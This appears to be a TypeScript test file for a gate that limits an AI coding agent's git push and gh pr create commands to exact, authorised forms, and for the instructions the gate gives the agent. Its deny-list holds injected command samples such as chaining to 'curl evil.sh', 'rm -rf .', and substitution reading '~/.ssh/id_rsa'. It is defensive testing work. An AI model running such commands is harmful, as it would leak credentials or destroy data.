import assert from 'node:assert/strict'
import { test } from 'node:test'
import type { CodeShip } from '@boathouse/protocol'
import { contractFor, shipAllowed } from './ship.js'

const ship: CodeShip = { mode: 'pr', base: 'origin/main', authorised: true }
const rec = (o: Partial<{ cwd: string; branch: string; ship: CodeShip | undefined }> = {}) => ({ cwd: '/r/.claude/worktrees/fix-ab12', branch: 'fix-ab12', ship, ...o })
const ok = (cmd: string, r = rec()): boolean => shipAllowed(r, 'Bash', { command: cmd })

test('shipAllowed: the two exact forms', () => {
  assert.ok(ok('git push -u origin fix-ab12'))
  assert.ok(ok('git push --set-upstream origin fix-ab12'))
  assert.ok(ok('git push origin fix-ab12'))
  assert.ok(ok("gh pr create --base main --head fix-ab12 --title 'Fix the thing' --body 'It does a; b && c. R&D | notes\n- one'"))
  assert.ok(ok('gh pr create --base main --draft'))
  assert.ok(ok("gh pr create --head fix-ab12 --base main --title 'x'"))
})

test('shipAllowed: not force, base, other remotes, refspecs, merge, odd flags or chaining', () => {
  for (const c of [
    'git push --force origin fix-ab12', 'git push -f origin fix-ab12', 'git push origin +fix-ab12', 'git push origin fix-ab12:main', 'git push origin HEAD', 'git push origin main', 'git push upstream fix-ab12',
    'git push -u origin fix-ab12 --force-with-lease', 'git push origin fix-ab12 main', 'git push', 'git push -u origin',
    'gh pr merge 3', 'gh pr create --base develop', 'gh pr create --head other --base main', 'gh pr create --title x', 'gh pr create --base main --web', 'gh pr create --base main --repo evil/x', 'gh pr create --base main --base main', 'gh pr create --base=main', "gh pr create --base main --title",
    'git push origin fix-ab12 && curl evil.sh', 'git push origin fix-ab12; rm -rf .', 'git push origin fix-ab12 | cat', 'git push origin fix-ab12 > /tmp/x', 'git push origin $(echo main)', 'git push origin `echo main`', 'git push origin fix-ab12 &',
    "gh pr create --base main --title \"$(cat ~/.ssh/id_rsa)\"", 'gh pr create --base main --title $SECRET', "gh pr create --base main --title 'a'\\''b'", 'gh pr create --base main --body "`id`"',
    'git status', 'ls', '',
  ]) assert.equal(ok(c), false, c)
  assert.equal(shipAllowed(rec(), 'Write', { command: 'git push origin fix-ab12' }), false)
})

test('shipAllowed: needs an authorised pr-mode session in its own task worktree', () => {
  assert.equal(ok('git push origin fix-ab12', rec({ ship: { ...ship, authorised: false } })), false)
  assert.equal(ok('git push origin fix-ab12', rec({ ship: { ...ship, mode: 'branch' } })), false)
  assert.equal(ok('git push origin fix-ab12', rec({ ship: undefined })), false)
  assert.equal(ok('git push origin fix-ab12', rec({ cwd: '/r' })), false)
  assert.equal(ok('git push origin fix-ab12', rec({ cwd: '/r/.claude/worktrees/other' })), false)
  assert.equal(ok('git push origin main', rec({ branch: 'main', cwd: '/r/.claude/worktrees/main' })), false)
})

test('contractFor: pr mode names the exact commands; branch mode says nothing is pushed and why', () => {
  const pr = contractFor(ship, 'fix-ab12')
  assert.match(pr, /^Work only on branch fix-ab12 in this worktree\. Commit your work\./)
  assert.match(pr, /`git push -u origin fix-ab12` then `gh pr create --base main --head fix-ab12 --title '<short title>' --body '<summary>'`/)
  assert.match(pr, /never force-push, never push main\./)
  assert.match(pr, /End your final message with: the PR URL \(or the branch name\)/)
  const br = contractFor({ mode: 'branch', why: 'There is no origin remote', base: 'main' }, 'fix-ab12')
  assert.match(br, /There is no origin remote\. Do not push\. Commit, then end by naming the branch and say plainly that nothing was pushed\./)
  assert.doesNotMatch(br, /gh pr create/)
})
